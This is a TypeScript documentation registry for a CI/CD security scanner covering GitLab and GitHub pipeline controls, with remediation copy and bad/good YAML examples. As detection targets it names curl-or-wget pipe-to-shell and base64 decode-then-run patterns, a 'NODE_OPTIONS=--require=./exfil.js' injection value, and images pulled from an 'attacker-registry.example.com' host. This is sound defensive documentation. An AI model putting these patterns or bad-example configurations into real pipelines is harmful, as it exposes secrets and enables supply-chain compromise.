/**
 * Plumber issues registry for documentation pages.
 *
 * One code, one concept - issue codes mirror the CLI's
 * `control/codes.go` registry, where each `ErrorCode` carries a single
 * title and description. Per-provider sub-blocks (`gitlab`, `github`)
 * exist to differ only in (a) example YAML - `.gitlab-ci.yml` vs.
 * `.github/workflows/*.yml` - and (b) whether the control applies at
 * all (omit the sub-block when the CLI doesn't ship that side, e.g.
 * ISSUE-309 is GitHub-only). The title, description, severity and
 * remediation copy should stay identical across providers within a
 * code; if they diverge the rule is conceptually two different things
 * and needs two different codes.
 */

export type Provider = "gitlab" | "github";
export type Severity = "critical" | "high" | "medium" | "low";
export type ProductScope = "all" | "cli" | "platform";
export type ControlStatus = "shipping" | "roadmap" | "removed";

/**
 * One ordered step in a UI / click-through remediation. `title` is the action
 * to take; `detail` holds optional sub-settings or caveats. Both fields
 * support the inline-markdown subset (`code`, **bold**, [links](…)).
 */
export interface RemediationStep {
  title: string;
  detail?: string;
}

export interface IssueProviderContent {
  title: string;
  category: string;
  severity: Severity;
  controlName: string;
  controlConfigKey: string;
  description: string;
  /**
   * Optional bullet points rendered as a list directly under the
   * description in the "What is this?" section. Each entry supports
   * inline `code`. Use for enumerations that read better as a list than
   * as inline "(a) … (b) …" prose.
   */
  descriptionPoints?: string[];
  impact: string;
  remediation: string;
  /**
   * Structured, ordered fix instructions rendered as a numbered list in the
   * "How to fix" section. Use this for UI / click-through fixes where a
   * config example would be misleading (e.g. toggling settings in the
   * GitHub/GitLab web UI). Each step has a `title` (the action) and an
   * optional `detail` (sub-settings, caveats). Both support inline `code`,
   * **bold**, and [links](…). When set, the `remediation` string is treated
   * as a short intro sentence above the list.
   */
  remediationSteps?: RemediationStep[];
  /**
   * YAML/config example showing the problematic configuration. Optional:
   * omit (together with `goodExample`) when the fix is UI-based and a config
   * diff would be misleading. Use `remediationSteps` instead.
   */
  badExample?: string;
  badExampleCaption?: string;
  /** YAML/config example showing the fixed configuration. Optional; see `badExample`. */
  goodExample?: string;
  goodExampleCaption?: string;
  /** Additional tips or notes */
  tips: string[];
  /**
   * Where this control applies: Plumber Platform and CLI (`all`),
   * Plumber Platform only (`platform`), or Open Source CLI analysis
   * only (`cli`). Omit for `all`.
   */
  productScope?: ProductScope;
  /** Related issue codes shown on the detail page. */
  relatedCodes: string[];
  /**
   * Where this control sits in the engine's lifecycle:
   *   - "shipping": findings reach the user when the control is enabled.
   *   - "roadmap":  the rego policy exists but findings are dropped by the
   *                 dev-side bench gate. Documented here so users can see
   *                 what is coming; not enabled in the bundled config.
   * Omit for "shipping" (the default).
   */
  status?: ControlStatus;
  /** Markdown shown in a warning banner on the detail page when status
   * is "removed" - explains why and links the advisory/issue. */
  removedNote?: string;
}

export interface IssueDoc {
  code: string;
  gitlab?: IssueProviderContent;
  github?: IssueProviderContent;
}

/** Roadmap issues and the "On the roadmap" docs section are hidden until enabled. */
export const SHOW_ROADMAP = false;

/** Whether this provider block is shown in lists, tabs, and detail panels.
 * "removed" content is never shown: the issue's detail route still exists
 * (old CLI docUrls must not 404) but redirects to the issues index. */
export function isVisibleProviderContent(content: IssueProviderContent): boolean {
  if (content.status === "removed") return false;
  return SHOW_ROADMAP || content.status !== "roadmap";
}

// ---------------------------------------------------------------------------
// Control catalog - single source of truth for "What it checks" and
// "Why it matters" copy.  Keyed by controlConfigKey; each entry holds one
// or two provider blocks depending on whether the wording differs per
// provider.  Issues reference a control via their controlConfigKey field;
// the catalog is the only place the descriptions live.
// ---------------------------------------------------------------------------

export type ControlCatalogEntry = {
  /** "What it checks" - shown in the Controls catalog table and on the
   *  dashboard control card. */
  controlDescription: string;
  /** "Why it matters" - consequence context shown alongside the description. */
  controlWhyItMatters: string;
};

export const controlCatalog: Record<
  string,
  { gitlab?: ControlCatalogEntry; github?: ControlCatalogEntry }
> = {
  pullRequestTargetMustNotCheckoutHead: {
    github: {
      controlDescription:
        "Flags workflows on the `pull_request_target` trigger that check out the PR head (`github.event.pull_request.head.sha` or `head_ref`): the PR author's code then runs with the base repository's secrets and a write-scoped `GITHUB_TOKEN`. A job-level same-repository guard silences the finding, since fork code never runs.",
      controlWhyItMatters:
        "The exact pattern behind the March 2025 tj-actions / reviewdog compromise: every step after the head checkout is a secret-exfiltration path. Prefer the `pull_request` trigger, which runs fork PRs without secret access.",
    },
  },
  containerImageMustComeFromAuthorizedSources: {
    gitlab: {
      controlDescription:
        "Verifies that container images used to run your CI/CD pipelines come from authorized and trusted sources.",
      controlWhyItMatters:
        "Helps mitigate security risks introduced by the use of malicious, compromised, or vulnerable images.",
    },
  },
  containerImageMustNotUseForbiddenTags: {
    gitlab: {
      controlDescription:
        "Verifies that container images used to run your CI/CD pipelines rely on authorized tags.",
      controlWhyItMatters:
        "Helps mitigate both security and functional risks introduced by the use of unverified, outdated, or compromised image versions.",
    },
    github: {
      controlDescription:
        "Same forbidden-tag policy (`latest`, `dev`, \u2026), applied to GitHub Actions container references. With the embedded option `containerImagesMustBePinnedByDigest: true`, any non-digest reference also fails.",
      controlWhyItMatters:
        "Mutable tags create non-reproducible builds and a path for surprise upgrades.",
    },
  },
  // `containerImagesMustBePinnedByDigest` is not a control: it is a boolean
  // field of `containerImageMustNotUseForbiddenTags` (default `true` on both
  // providers) and its finding is ISSUE-103. It has no catalog row of its own.
  cicdVariablesMustBeProtected: {
    gitlab: {
      controlDescription:
        "Verifies that CI/CD variables used in a project have the protected field enabled.",
      controlWhyItMatters:
        "Ensures sensitive values are restricted to protected branches or tags, reducing unauthorized exposure.",
    },
  },
  cicdVariablesMustBeMasked: {
    gitlab: {
      controlDescription:
        "Verifies that CI/CD variables used in a project have the masked field enabled.",
      controlWhyItMatters:
        "Prevents variable values from being exposed in pipeline logs, reducing the risk of leaks.",
    },
  },
  pipelineMustNotIncludeHardcodedJobs: {
    gitlab: {
      controlDescription:
        "Verifies that no hardcoded job is used in CI/CD pipelines.",
      controlWhyItMatters:
        "Improves maintainability and keeps pipelines aligned with best practices.",
    },
  },
  includesMustBeUpToDate: {
    gitlab: {
      controlDescription:
        "Verifies that the included pipelines are up-to-date compared to their source.",
      controlWhyItMatters:
        "Reduces risks from outdated or vulnerable templates.",
    },
  },
  includesMustNotUseForbiddenVersions: {
    gitlab: {
      controlDescription:
        "Verifies that the included refs are using specified tags.",
      controlWhyItMatters:
        "Prevents reliance on insecure or unapproved references.",
    },
  },
  externalRefsMustNotCollide: {
    gitlab: {
      controlDescription:
        "Flags `include:` refs (project `ref:` or CI/CD component `@version`) that resolve upstream as both a tag and a branch. API-backed: stays silent when the upstream probe cannot run.",
      controlWhyItMatters:
        "A tag deletion or rename can silently rebind the include to a mutable branch, swapping the revision that runs. Pin by commit SHA.",
    },
    github: {
      controlDescription:
        "Flags `uses: owner/repo@ref` references that resolve upstream as both a tag and a branch. API-backed: stays silent when the upstream probe cannot run.",
      controlWhyItMatters:
        "A tag deletion, rename, or typo can silently switch which revision runs. Pin by 40-char commit SHA.",
    },
  },
  pipelineMustIncludeTemplate: {
    gitlab: {
      controlDescription:
        "Verifies that the projects contain specific templates. This control can also allow overriding certain variables in the included templates.",
      controlWhyItMatters:
        "Ensures pipelines follow the security practices your policy requires.",
    },
  },
  pipelineMustIncludeComponent: {
    gitlab: {
      controlDescription:
        "Verifies that the projects contain specific GitLab components. This control can also allow overriding certain variables in the included components.",
      controlWhyItMatters:
        "Ensures pipelines integrate mandatory security steps.",
    },
  },
  // `pipelineMustIncludeRequiredPhases` (ISSUE-407) was a control of the
  // retired static engine. The Plumber CLI, the only analysis engine, does not
  // declare it, so it has no catalog row: see the removal note on ISSUE-407.
  pipelineMustNotEnableDebugTrace: {
    gitlab: {
      controlDescription:
        "Verifies that `CI_DEBUG_TRACE` and `CI_DEBUG_SERVICES` are not enabled in the pipeline configuration.",
      controlWhyItMatters:
        "Prevents exposure of all CI/CD variable values in job logs, including secrets and tokens.",
    },
    github: {
      controlDescription:
        "Static `env:` (workflow/job/step, merged per job): truthy literals plus GitHub expressions on forbidden names. Also `run:` lines that write forbidden names to `$GITHUB_ENV`.",
      controlWhyItMatters:
        "Debug toggles dump masked secrets into logs. Org/repo Variables with no YAML reference and UI \u201cRe-run with debug logging\u201d remain out of scope.",
    },
  },
  pipelineMustNotUseUnsafeVariableExpansion: {
    gitlab: {
      controlDescription:
        "Detects user-controlled CI variables expanded in shell re-interpretation contexts (`eval`, `sh -c`/`bash -c`, `envsubst` or `xargs` piped into a shell, `source`/`.` sourcing).",
      controlWhyItMatters:
        "Prevents command injection via crafted branch names, MR titles, or commit messages (OWASP CICD-SEC-1).",
    },
  },
  pipelineMustNotOverrideJobVariables: {
    gitlab: {
      controlDescription:
        "Detects controlled CI/CD variables redefined in `.gitlab-ci.yml` that should only be set in GitLab CI/CD Settings.",
      controlWhyItMatters:
        "Reduces risk of tampering with scanner settings or other governed variables via pipeline YAML.",
    },
  },
  securityJobsMustNotBeWeakened: {
    gitlab: {
      controlDescription:
        "Detects security scanning jobs (SAST, Secret Detection, Container Scanning, etc.) weakened by `allow_failure: true`, `rules:` overrides with `when: never` / `when: manual`, or `when: manual` at job level.",
      controlWhyItMatters:
        "Prevents silently neutralized security scans that give a false sense of security (OWASP CICD-SEC-4).",
    },
    github: {
      controlDescription:
        "Detects security scanning jobs (glob-matched via `securityJobPatterns`) that set `continue-on-error: true`, so scan failures never fail the pipeline.",
      controlWhyItMatters:
        "Same OWASP CICD-SEC-4 pattern as on GitLab: a green pipeline that secretly skipped its security scan is worse than no scan.",
    },
  },
  pipelineMustNotExecuteUnverifiedScripts: {
    gitlab: {
      controlDescription:
        "Detects jobs that download and immediately execute scripts from the internet (`curl | bash`, `wget | sh`, download-then-execute, base64 pipe-to-shell) without integrity verification.",
      controlWhyItMatters:
        "Prevents supply chain attacks where a compromised URL serves a modified script that exfiltrates secrets (OWASP CICD-SEC-3, CICD-SEC-8).",
    },
    github: {
      controlDescription:
        "Detects workflow steps that download and immediately execute scripts (`curl | bash`, `wget | sh`, download-then-execute, base64 pipe-to-shell) without integrity verification.",
      controlWhyItMatters:
        "Blocks Megalodon-style supply-chain execution in GitHub Actions: a compromised URL or obfuscated inline payload runs with the job's `GITHUB_TOKEN` and secrets (OWASP CICD-SEC-3, CICD-SEC-8).",
    },
  },
  pipelineMustNotUseDockerInDocker: {
    gitlab: {
      controlDescription:
        "Detects Docker-in-Docker (`docker:dind`) services and insecure daemon configuration (for example plaintext Docker API).",
      controlWhyItMatters:
        "Reduces container escape and lateral movement risk on shared runners; prefer Kaniko or Buildah for image builds.",
    },
    github: {
      controlDescription:
        "Detects DinD service usage and insecure daemon configuration in workflow jobs.",
      controlWhyItMatters:
        "Container escape and lateral movement risk applies to self-hosted runners the same way it does to GitLab shared runners.",
    },
  },
  branchMustBeProtected: {
    gitlab: {
      controlDescription:
        "Verifies that the project configuration respects the protection, push, merge and owner approval on included branch names.",
      controlWhyItMatters:
        "Prevents unauthorized modifications and enforces branch protection standards.",
    },
    github: {
      controlDescription:
        "Reads both classic Branch Protection and any Repository or Organization Ruleset covering the branch. Verifies required reviews, force-push prevention, code-owner approval, and status checks against the merged effective configuration (stricter wins).",
      controlWhyItMatters:
        "Prevents direct push and force-push attacks on protected refs even when half the protection lives in classic Branch Protection and the other half in a Ruleset.",
    },
  },
  mergeRequestApprovalRulesMustRequireMinimumApprovals: {
    gitlab: {
      controlDescription:
        "Verifies that the project merge request approval rules that cover all protected branches have a minimum number of approval requirements.",
      controlWhyItMatters:
        "Prevents unreviewed code from being merged, reducing security risks.",
    },
  },
  mergeRequestApprovalSettingsMustBeCompliant: {
    gitlab: {
      controlDescription:
        "Verifies that the project's merge request approval settings meet your expectations: who may approve (authors, committers), whether approval rules can be overridden per merge request, whether approving requires re-authentication, and what happens to approvals when a commit is added. Requires GitLab Premium or Ultimate.",
      controlWhyItMatters:
        "Approval settings sit above every approval rule: if authors can approve their own merge requests or approvals survive new commits, the review requirement can be satisfied without anyone reviewing the code that ships.",
    },
  },
  mergeRequestApprovalRulesMustCoverAllProtectedBranches: {
    gitlab: {
      controlDescription:
        "Verifies that the protected branches have at least one approval rule.",
      controlWhyItMatters:
        "Ensures protected branches cannot bypass review processes.",
    },
  },
  mergeRequestSettingsMustBeCompliant: {
    gitlab: {
      controlDescription:
        "Verifies that the project's merge request settings are correct in terms of merge method, resolving differences, squashing, etc.",
      controlWhyItMatters:
        "Reduces risk of unauthorized or insecure code changes.",
    },
  },
  jobsMustRunOnAuthorizedRunners: {
    gitlab: {
      controlDescription:
        "Verifies that the jobs reading secrets (or the capabilities you choose) ask for an authorized runner through their tags: a runner you list, without a forbidden tag, and not one GitLab.com operates.",
      controlWhyItMatters:
        "A job that pulls secrets, signs code or deploys hands its credentials to whatever runner picks it up. On a runner the organization does not control, those secrets leave its infrastructure.",
    },
    github: {
      controlDescription:
        "Verifies that the jobs reading secrets (or the capabilities you choose) ask for an authorized runner through their `runs-on:` labels or runner group: a runner you list, without a forbidden label, and not a GitHub-hosted one.",
      controlWhyItMatters:
        "A job that pulls secrets, signs code or deploys hands its credentials to whatever runner picks it up. On a runner the organization does not control, those secrets leave its infrastructure.",
    },
  },
  numberOfProjectMembersMustRespectQuota: {
    gitlab: {
      controlDescription:
        "Verifies that the number of project members with the Owner, Maintainer and Developer roles, and the total number of members, stay within the bounds you configure.",
      controlWhyItMatters:
        "Too many Owners or Maintainers widens who can change protected branches and project settings; too few of a role thins out review and recovery capacity.",
    },
  },
  // `numberOfGroupMembersMustRespectQuota` (ISSUE-508) was a control of the
  // retired static engine and is not declared by the CLI, so it has no
  // catalog row: see the removal note on that code.
  projectMustHaveSecurityPolicySource: {
    gitlab: {
      controlDescription:
        "Verifies that the project directly links the expected GitLab security policy project. A source inherited from a parent group does not count: the check reads the project's own link.",
      controlWhyItMatters:
        "Ensures the security policy is applied and reduces the risk of unmanaged vulnerabilities. Security policies require the GitLab Ultimate tier.",
    },
  },
  workflowsMustHaveExplicitName: {
    github: {
      controlDescription:
        "Verifies that every workflow declares a top-level name instead of falling back to its file path in the Actions UI and status checks.",
      controlWhyItMatters:
        "Required status checks bind to the resolved workflow name, so a file rename can silently disable a compliance gate when the name is implicit.",
    },
  },
  workflowsMustBeValid: {
    github: {
      controlDescription:
        "Verifies that every file under `.github/workflows` can be parsed as a workflow (no undefined anchor, duplicate key or syntax error). On by default; the other workflow files are scored whatever this finds, and when every file is invalid the controls that read them show as not evaluated.",
      controlWhyItMatters:
        "GitHub refuses a workflow file it cannot read and runs nothing from it, so a broken file is a test, a scan or a release gate that silently stopped existing.",
    },
  },
  actionsMustBePinnedByCommitSha: {
    github: {
      controlDescription:
        "Verifies step-level `uses:` references and job-level reusable-workflow calls are pinned by a 40-character commit SHA, not a mutable tag or branch. Local `./…` actions and `trustedOwners` (default: `actions`, `github`) are exempt. A tag backed by an immutable GitHub release counts as pinned.",
      controlWhyItMatters:
        "Defends against the March 2025 tj-actions / reviewdog supply chain compromise pattern (CVE-2025-30066), where attackers retag actions to point at malicious code that then runs with the caller's secrets.",
    },
  },
  actionsMustNotBeArchived: {
    github: {
      controlDescription:
        "Step-level `uses: owner/repo@ref` in committed workflows. Queries GitHub for `archived: true` (one cached API call per `owner/repo`). Requires `gh` / `GH_TOKEN`; abstains without auth.",
      controlWhyItMatters:
        "Archived repos stop receiving patches. Also inspects the composite actions and called workflows referenced from committed workflow files, though not local actions or runtime installs. PBOM: `archived: true`.",
    },
  },
  actionRefsMustExistUpstream: {
    github: {
      controlDescription:
        "Flags a step pinned to a 40-character commit SHA that the upstream repository confirms does not exist. Owner-agnostic (first- and third-party alike); non-SHA refs, local `./…` actions, and `docker://` images are out of scope. Requires `gh` / `GH_TOKEN`.",
      controlWhyItMatters:
        "A SHA absent upstream is either a typo (the runner falls back to the default branch) or a commit that was removed or never pushed upstream, so the pin resolves nowhere. Fires only when the API confirms the commit is absent from a readable repo; a SHA it cannot verify (private repo, rate limit, network) stays silent, so a valid pin is never mislabeled. It does not detect a fork-network impostor commit (one pushed to a fork of the upstream repo), which GitHub serves as present from the parent.",
    },
  },
  githubActionMustComeFromAuthorizedSources: {
    github: {
      controlDescription:
        "Restricts every step-level `uses:` and job-level reusable-workflow `uses:` to authorized sources: GitHub-official owners (`actions/*`, `github/*`), the scanned repo's own org (`trustSameOrgActions`, default on), a `trustedGithubActions` allowlist (exact `owner/repo` or `owner/*` wildcard), or a `minimumStars` popularity floor.",
      controlWhyItMatters:
        "Third-party actions run with the caller's `GITHUB_TOKEN` and secrets, so an unvetted owner is a direct supply-chain entry point. The star floor also catches rename/re-creation namespace squats. Local `./…` and `docker://` refs are exempt; `minimumStars` needs API auth and falls back to the allowlist without it.",
    },
  },
  actionsMustNotCarryKnownCVEs: {
    github: {
      controlDescription:
        "Same step-level `uses:` scope as ISSUE-702. Queries GitHub Advisory Database (`actions` ecosystem); semver-filters by `vulnerable_version_range` when the ref resolves to a release version. Refs that cannot be resolved (a SHA with no release tag, a mutable non-numeric tag) abstain with a 'could not verify' warning.",
      controlWhyItMatters:
        "Catches known-vulnerable action versions (e.g. tj-actions CVE-2025-30066). Requires API auth; abstains without it. PBOM: `hasCve` + `advisories: [GHSA-\u2026]`.",
    },
  },
  actionsMustNotExecuteMutableRemoteCode: {
    github: {
      controlDescription:
        "Reads each third-party action's own source (not just how you reference it) and flags an action that fetches a script from a moving ref: a branch such as `main`/`master`, not a tag or SHA and runs it at runtime with no checksum. Graded by intent: an in-the-open fetch (ISSUE-714, high), a deliberately obfuscated decode-then-run such as `base64 -d | sh` or `eval(atob(…))` (ISSUE-715, critical), or a source Plumber could not fetch to check, e.g. a Docker-image action or a private / GHES host (ISSUE-716, informational).",
      controlWhyItMatters:
        "Pinning an action by commit SHA does not reach code the action fetches live at runtime. The canonical case is [`anchore/scan-action`](https://github.com/anchore/scan-action/blob/e1165082ffb1fe366ebaf02d8526e7c4989ea9d2/action.js#L39), which downloads and runs `grype`'s `install.sh` from that repo's `main` branch: anyone who can retag or compromise that branch executes arbitrary code in your job with its token and secrets, and nothing changes where your pin can see it. A clean result means \"no known pattern seen\", not \"safe\".",
    },
  },
  workflowMustNotInjectUserInputInScripts: {
    github: {
      controlDescription:
        "Detects attacker-controlled free-text expressions (`github.event.*` titles, bodies, branch names, commit messages, fork metadata, author identity, plus `github.head_ref`) inlined directly into `run:` shell scripts. Numeric, boolean, enum and SHA fields are deliberately not flagged.",
      controlWhyItMatters:
        "Workflow template-injection is the GitHub Actions equivalent of SQL injection: the PR title or branch name becomes part of the executed shell command.",
    },
  },
  workflowMustNotWriteUntrustedContentToGitHubEnv: {
    github: {
      controlDescription:
        "Flags a `run:` step where attacker-controlled free text (same field list as ISSUE-207) reaches `$GITHUB_ENV` or `$GITHUB_PATH`: inlined directly, dereferenced from an `env:`-bound shell variable, or written through a heredoc body (sinks: `>>`, `>`, `tee`).",
      controlWhyItMatters:
        "Both files are sticky: every later step inherits the variable or PATH entry. An attacker-controlled value can set `NODE_OPTIONS=--require=./exfil.js` or front-load a malicious PATH directory and hijack later steps. Worst under `pull_request_target` / `workflow_run`, where the run carries secrets.",
    },
  },
  reusableWorkflowsMustNotInheritSecrets: {
    github: {
      controlDescription:
        "Flags callers that pass `secrets: inherit` instead of declaring the secrets the callee needs.",
      controlWhyItMatters:
        "Inheriting hands every caller secret to the reusable workflow, so a third-party reusable workflow sees secrets it should never see.",
    },
  },
  workflowsMustDeclarePermissions: {
    github: {
      controlDescription:
        "Flags each job whose effective permissions are undeclared: no job-level `permissions:` block and no workflow-level one to fall back to, so the GITHUB_TOKEN keeps the repository default.",
      controlWhyItMatters:
        "Implicit permissions default to whatever the repo / org allows, often write-all. Explicit minimum scopes shrink blast radius on a token leak.",
    },
  },
  workflowMustNotUseDangerousTriggers: {
    github: {
      controlDescription:
        "Flags jobs that combine a secret-bearing, fork-influenceable trigger (`workflow_run`, `issue_comment`, `pull_request_review`, `pull_request_review_comment`, `discussion`, `discussion_comment`, `gollum`, `fork`) with a checkout of fork-controlled code and no same-repo or trusted-author guard. The trigger alone is never flagged; `pull_request_target` is owned by ISSUE-804.",
      controlWhyItMatters:
        "These triggers run with the base repository's secrets while unprivileged users can fire them; add a fork-controlled checkout and attacker code executes with those secrets (the March 2025 tj-actions vector, CVE-2025-30066).",
    },
  },
  workflowMustNotGrantPermissionsWriteAll: {
    github: {
      controlDescription:
        "Static `permissions:` in workflow YAML. Flags only the literal shortcut `write-all` (workflow-level propagates to every job). Not `read-all`, not scope maps like `contents: write`, not missing blocks (ISSUE-801).",
      controlWhyItMatters:
        "`write-all` grants every `GITHUB_TOKEN` scope at once. Pair with ISSUE-801 for jobs with no explicit block.",
    },
  },
  workflowMustIncludeRequiredActions: {
    github: {
      controlDescription:
        "Asserts that every workflow file under `.github/workflows/` collectively references a configured set of required actions or reusable workflows. Step-level `uses:` and job-level reusable-workflow `uses:` both count. Matching is ref-agnostic with a slash-guard against accidental prefix collisions.",
      controlWhyItMatters:
        "Closes the gap between an org-wide policy that says \"every repo runs the security suite\" and a per-repo workflow that quietly dropped the `uses:` line. Disabled by default; opt in once the required action set is settled.",
    },
  },
  workflowMustNotExportEntireSecretsContext: {
    github: {
      controlDescription:
        "Flags a job that serialises the whole `secrets` context with `toJson(secrets)` or `toJSON(secrets)` into a `run:` script, an `env:` binding, or an action `with:` input. Scoped references like `${{ secrets.NPM_TOKEN }}` are the intended pattern and stay silent.",
      controlWhyItMatters:
        "GitHub's log redaction masks known secret values, not a JSON blob derived from them, so a single `echo` of the dump leaks every repository, organisation and environment secret the job can see, and a compromised reusable action gets them directly. Pass each secret by name instead.",
    },
  },
  untrustedTriggersMustNotWriteCache: {
    github: {
      controlDescription:
        "Flags a job whose triggers include an event GitHub restricts to read-only cache access (`pull_request_target`, `issue_comment`, `workflow_run`, `discussion`...) and whose `cache-mode` (the job's own, else the workflow's) is `write` or `write-only`. `push`, `workflow_dispatch`, `repository_dispatch`, `delete`, `registry_package`, `page_build`, `schedule`, `pull_request` and its review events, `release` and `merge_group` are safe. An exempted workflow or job is listed in the output as accepted risk.",
      controlWhyItMatters:
        "GitHub isolates caches by ref: a run restores caches from its own ref and from the default branch, and only trusted triggers can write the default branch's. An explicit `cache-mode: write` lifts the read-only default of a low-trust event, so code running in that job (a comment body, a pull request's head, an upstream run's artifact) can poison caches every default-branch run restores, release and publish jobs included.",
    },
  },
  checkoutMustNotPersistCredentials: {
    github: {
      controlDescription:
        "Flags an `actions/checkout` step that does not set `persist-credentials: false`, which leaves the GITHUB_TOKEN written into the cloned repository's `.git/config`. The finding is graded by whether the token can actually leave the job: ISSUE-307 (low) when the credential merely persists, ISSUE-310 (high) when a later `actions/upload-artifact` step uploads a `.git`-inclusive path and packs the token into a downloadable artifact.",
      controlWhyItMatters:
        "A persisted credential on its own dies with the job, so it is hygiene rather than an exposure. It becomes a real leak the moment the workspace root is uploaded as an artifact: artifacts are downloadable, anonymously on public repositories, and the token comes with them. This is the ArtiPACKED pattern. Either fix closes it - `persist-credentials: false`, or a scoped upload path such as `dist/` instead of `.`.",
    },
  },
  "mise-en-place": {
    gitlab: {
      controlDescription:
        "Verifies the mise files of the repository: that every config has a committed, up to date lockfile whose downloads carry checksums and trusted provenance, that no tool requests a forbidden version such as latest, that tools come from authorized sources, that every mise project declares the required tasks, and, when required, that the repository uses mise at all.",
      controlWhyItMatters:
        "When CI installs its tools with mise, `mise.toml` and `mise.lock` decide what runs in the pipeline. A missing lockfile, a moving version or an untrusted source lets a different build reach CI than the one that was reviewed.",
    },
    github: {
      controlDescription:
        "Verifies the mise files of the repository: that every config has a committed, up to date lockfile whose downloads carry checksums and trusted provenance, that no tool requests a forbidden version such as latest, that tools come from authorized sources, that every mise project declares the required tasks, and, when required, that the repository uses mise at all.",
      controlWhyItMatters:
        "When CI installs its tools with mise, `mise.toml` and `mise.lock` decide what runs in the pipeline. A missing lockfile, a moving version or an untrusted source lets a different build reach CI than the one that was reviewed.",
    },
  },
};

/** Look up catalog entry for a control + provider combination. */
export function getControlCatalogEntry(
  controlConfigKey: string,
  provider: Provider,
): ControlCatalogEntry | undefined {
  return controlCatalog[controlConfigKey]?.[provider];
}

/** Shared codes that keep provider-specific titles (GitHub wording differs). */
const PROVIDER_SPECIFIC_ISSUE_TITLES = new Set(["ISSUE-203"]);

/**
 * Docs title for a provider. When an issue exists on both GitLab and GitHub,
 * both tabs use the GitLab title so the shared ISSUE-XXX identity stays consistent,
 * except for codes listed in PROVIDER_SPECIFIC_ISSUE_TITLES.
 */
export function issueDisplayTitle(doc: IssueDoc, provider: Provider): string | null {
  const content = doc[provider];
  if (!content) return null;
  if (doc.gitlab && doc.github && !PROVIDER_SPECIFIC_ISSUE_TITLES.has(doc.code)) {
    return doc.gitlab.title;
  }
  return content.title;
}

// ---------------------------------------------------------------------------
// mise-en-place: one control for both providers, read from the mise files
// rather than the CI file, so each code carries the same content on both tabs.
// ---------------------------------------------------------------------------

type MiseIssueContent = Omit<IssueProviderContent, "category" | "controlName" | "controlConfigKey" | "productScope">;

function miseIssue(code: string, content: MiseIssueContent): IssueDoc {
  const block: IssueProviderContent = {
    ...content,
    category: "Package Managers and Lockfiles",
    controlName: "mise-en-place",
    controlConfigKey: "mise-en-place",
    productScope: "cli",
  };
  return { code, gitlab: block, github: { ...block } };
}

export const issues: Record<string, IssueDoc> = {

  "ISSUE-101": {
    code: "ISSUE-101",
    gitlab: {
      title: "Untrusted image source",
      category: "CI/CD Container Images",
      severity: "high",
      controlName: "Container images must come from authorized sources",
      controlConfigKey: "containerImageMustComeFromAuthorizedSources",
      description:
        "The origin of a container image you are using to run your CI/CD is not trusted, posing a security risk.",
      impact:
        "Untrusted image sources can introduce malicious code into your pipeline. For instance, a malicious image can steal your API tokens, your source code, and even alter it.",
      remediation:
        "Replace the container image with an image coming from a source declared as trusted in your Policy controls.",
      badExample: `# .gitlab-ci.yml: ❌ Images from untrusted registries
security-scan:
  image: untrusted-registry.example.com/scanner:2.0
  script:
    - scan --project .

sast:
  image: attacker-registry.example.com/malicious/sast:latest
  script:
    - sast-scan .`,
      badExampleCaption: "Images from unknown registries could be compromised.",
      goodExample: `# .gitlab-ci.yml: ✅ Images from authorized registries
security-scan:
  image: registry.gitlab.com/security-products/secrets:7
  script:
    - scan --project .

sast:
  image: $CI_REGISTRY_IMAGE/custom-sast:1.2.0
  script:
    - sast-scan .`,
      goodExampleCaption: "Only images from trusted registries should be used.",
      tips: [
        "Enable `trustDockerHubOfficialImages: true` to allow official Docker Hub images (e.g., `python`, `node`).",
        "Use wildcard patterns in `trustedUrls` (e.g., `gcr.io/your-org/*`).",
        "Consider setting up a private registry mirror for external images.",
      ],
      relatedCodes: ["ISSUE-102"],
    },
    github: {
      title: "Untrusted image source",
      category: "CI/CD Container Images",
      severity: "high",
      controlName: "Container images must come from authorized sources",
      controlConfigKey: "containerImageMustComeFromAuthorizedSources",
      description:
        "A workflow job runs in a container or service image pulled from a registry that is not in your trusted-sources list.",
      impact:
        "An untrusted registry can serve a backdoored image. Once the runner pulls it, the image executes inside the job with access to whichever secrets the job uses: `GITHUB_TOKEN`, deploy keys, AWS credentials.",
      remediation:
        "Replace the image with one from a registry declared as trusted in the control's configuration. For public images, prefer `ghcr.io/owner/...` (where `owner` is a vetted organisation) or Docker Hub Official Images.",
      badExample: `# .github/workflows/test.yml: ❌ Untrusted registries
name: test
on: [push]
jobs:
  test:
    runs-on: ubuntu-latest
    container:
      image: untrusted-registry.example.com/scanner:2.0
    steps:
      - run: scan --project .
  api:
    runs-on: ubuntu-latest
    services:
      redis:
        image: attacker-registry.example.com/redis:latest
    steps:
      - run: pytest`,
      badExampleCaption: "Both the container image and the service image come from registries not in the trusted-source list.",
      goodExample: `# .github/workflows/test.yml: ✅ Trusted registries only
name: test
on: [push]
jobs:
  test:
    runs-on: ubuntu-latest
    container:
      image: ghcr.io/my-org/scanner:2.0
    steps:
      - run: scan --project .
  api:
    runs-on: ubuntu-latest
    services:
      redis:
        image: redis:7-alpine   # Docker Hub Official Image
    steps:
      - run: pytest`,
      goodExampleCaption: "Images come from ghcr.io (your org) or Docker Hub Official Images.",
      tips: [
        "Enable `trustDockerHubOfficialImages: true` to allow short references like `redis:7-alpine` without listing each one.",
        "Use wildcard patterns in `trustedUrls` (`ghcr.io/my-org/*`).",
        "GitHub container references include `jobs.*.container`, `jobs.*.services.*`, and `uses: docker://...` action refs.",
      ],
      status: "roadmap",
      relatedCodes: ["ISSUE-102", "ISSUE-706"],
    },
  },

  "ISSUE-102": {
    code: "ISSUE-102",
    gitlab: {
      title: "Forbidden container image tag",
      category: "CI/CD Container Images",
      severity: "medium",
      controlName: "Container images must not use forbidden reference",
      controlConfigKey: "containerImageMustNotUseForbiddenTags",
      description:
        "A container image used to run a CI/CD job is using a tag that is forbidden by your configuration.",
      impact:
        "Using forbidden tags can result in insecure containers running in your CI/CD pipelines or unexpected breaking changes. For instance, if your pipeline uses the `latest` tag, it might pull a compromised, untested, or breaking image.",
      remediation:
        "Update the image tag to a tag allowed by your Policy controls.",
      badExample: `# .gitlab-ci.yml: ❌ Uses "latest" tag (forbidden)
build:
  image: python:latest
  script:
    - pip install -r requirements.txt
    - python setup.py build

lint:
  image: golangci/golangci-lint:latest
  script:
    - golangci-lint run`,
      badExampleCaption: "These jobs use the `latest` tag, which is mutable and may change unexpectedly.",
      goodExample: `# .gitlab-ci.yml: ✅ Uses specific version tags
build:
  image: python:3.12.1
  script:
    - pip install -r requirements.txt
    - python setup.py build

lint:
  image: golangci/golangci-lint:v1.62.2
  script:
    - golangci-lint run`,
      goodExampleCaption: "Specific version tags ensure reproducible builds.",
      tips: [
        "Common forbidden tags include: `latest`, `dev`, `staging`, `main`, `master`.",
